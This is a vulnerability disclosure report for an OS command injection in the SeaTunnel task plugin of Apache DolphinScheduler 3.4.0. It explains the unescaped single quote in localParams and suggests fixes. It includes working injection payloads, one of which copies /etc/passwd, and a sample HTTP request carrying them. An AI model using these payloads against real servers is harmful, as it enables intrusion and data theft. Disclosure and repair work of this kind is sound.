# Apache DolphinScheduler SeaTunnel Task localParams OS Command Injection

# Project OF AFFECTED PRODUCT(S)

- Apache DolphinScheduler

## Vendor Homepage

- https://dolphinscheduler.apache.org/

# AFFECTED AND/OR FIXED VERSION(S)

## submitter

Choco094late

## Vulnerable File

- dolphinscheduler-task-plugin/dolphinscheduler-task-seatunnel/src/main/java/org/apache/dolphinscheduler/plugin/task/seatunnel/SeatunnelTask.java

## VERSION(S)

- Apache DolphinScheduler: 3.4.0
- Apache SeaTunnel: 2.3.12

## Software Link

- `https://github.com/apache/dolphinscheduler`

# PROBLEM TYPE

## Vulnerability Type

- OS Command Injection

## Root Cause

- An OS Command Injection vulnerability was found in the 'SeaTunnel Task Plugin' of 'Apache DolphinScheduler'. The reason for this issue is that the application constructs shell commands using user-supplied data from the 'localParams' configuration without proper escaping. Specifically, in the `SeatunnelTask.java` file, the code iterates over custom parameters and appends them to the command string using the format `String.format("%s='%s'", k, v)` (assigning them to the `-i` argument). It fails to sanitize or escape single quotes within the value `v`. This allows attackers to close the intended single-quoted string and inject arbitrary shell commands.

## Impact

- Authenticated attackers can exploit this Command Injection vulnerability to execute arbitrary operating system commands on the server hosting the DolphinScheduler Worker service. This can result in full system compromise, unauthorized access to sensitive data (database credentials, configuration files), lateral movement within the cluster, and denial of service.

# DESCRIPTION

- During the security review of "Apache DolphinScheduler", I discovered a critical OS Command Injection vulnerability in the SeaTunnel task component. This vulnerability stems from insufficient validation and escaping of the `localParams` value when generating the execution script for SeaTunnel jobs. When a user defines a custom parameter in a SeaTunnel task, the backend directly concatenates this value into the shell command string. An attacker with permissions to create or edit workflows can inject malicious shell metacharacters to break out of the argument list and execute independent commands. Authentication is required to exploit this vulnerability.

# Vulnerability details and POC

## Vulnerability location:

- 'value' field within the 'localParams' JSON array in SeaTunnel Task definition.

## Payload:

```bash
'; touch /tmp/pwned_success; #
```

```bash
';cat /etc/passwd>/tmp/pwned_passwd; #'
```

## Exploit Logic:

The vulnerable code constructs the command like this:
`... -i parameter_name='USER_INPUT' ...`

By injecting the payload, the resulting command executed by the system becomes:
`... -i parameter_name=''; touch /tmp/pwned_success; #'' ...`

The first quote closes the empty string, the semicolon separates the commands, the malicious command executes, and the hash symbol comments out the trailing quote to prevent syntax errors.

## HTTP Request POC:

the real payload is:
./poc.py


the simplified payload is:
```http
POST /dolphinscheduler/projects/{projectCode}/workflow-definition HTTP/1.1
Host: target-ip:12345
Content-Type: application/x-www-form-urlencoded
...
taskDefinitionJson=[{
    "taskType": "SEATUNNEL",
    "taskParams": {
        "localParams": [
            {
                "prop": "vulnerable_param",
                "direct": "IN",
                "type": "VARCHAR",
                "value": "';cat /etc/passwd>/tmp/pwned_passwd; #"
            }
        ],
        "startupScript": "seatunnel.sh",
        "useCustom": true
    }
    ...
}]
```

## Proof of Concept Screenshots:

The following screenshots demonstrate the successful exploitation of this vulnerability:

### 1. PoC Script Execution

The PoC script successfully logs into DolphinScheduler, creates a malicious workflow using the localParams injection point, and confirms remote code execution:

![](./assets/1.png)

### 2. RCE Confirmation in Worker Container

Verification that the malicious file was created in the Worker container, confirming successful command execution:

![](./assets/2.png)

### 3. Workflow Definition in DolphinScheduler UI

The malicious workflow "poc_vuln2_exploit_1772454775" shown in the DolphinScheduler web interface:

![](./assets/3.png)

### 4. Project List View

The PoC test project created during the exploitation process:

![](./assets/4.png)

# Suggested repair

1. **Input Sanitization and Escaping:**
   Implement a strict escaping mechanism for shell arguments. Specifically, before concatenating the parameter value into the command string, escape all single quotes. For Bash, a common technique is to replace every instance of `'` with `'"'"'`.

2. **Use Safe Command Execution:**
   Whenever possible, avoid building shell commands via string concatenation. Use Java's `ProcessBuilder` API which handles argument parsing and separation securely, treating arguments as data rather than executable code.

3. **Validation:**
   Restrict the characters allowed in parameter values if they are intended to be strictly alphanumeric.
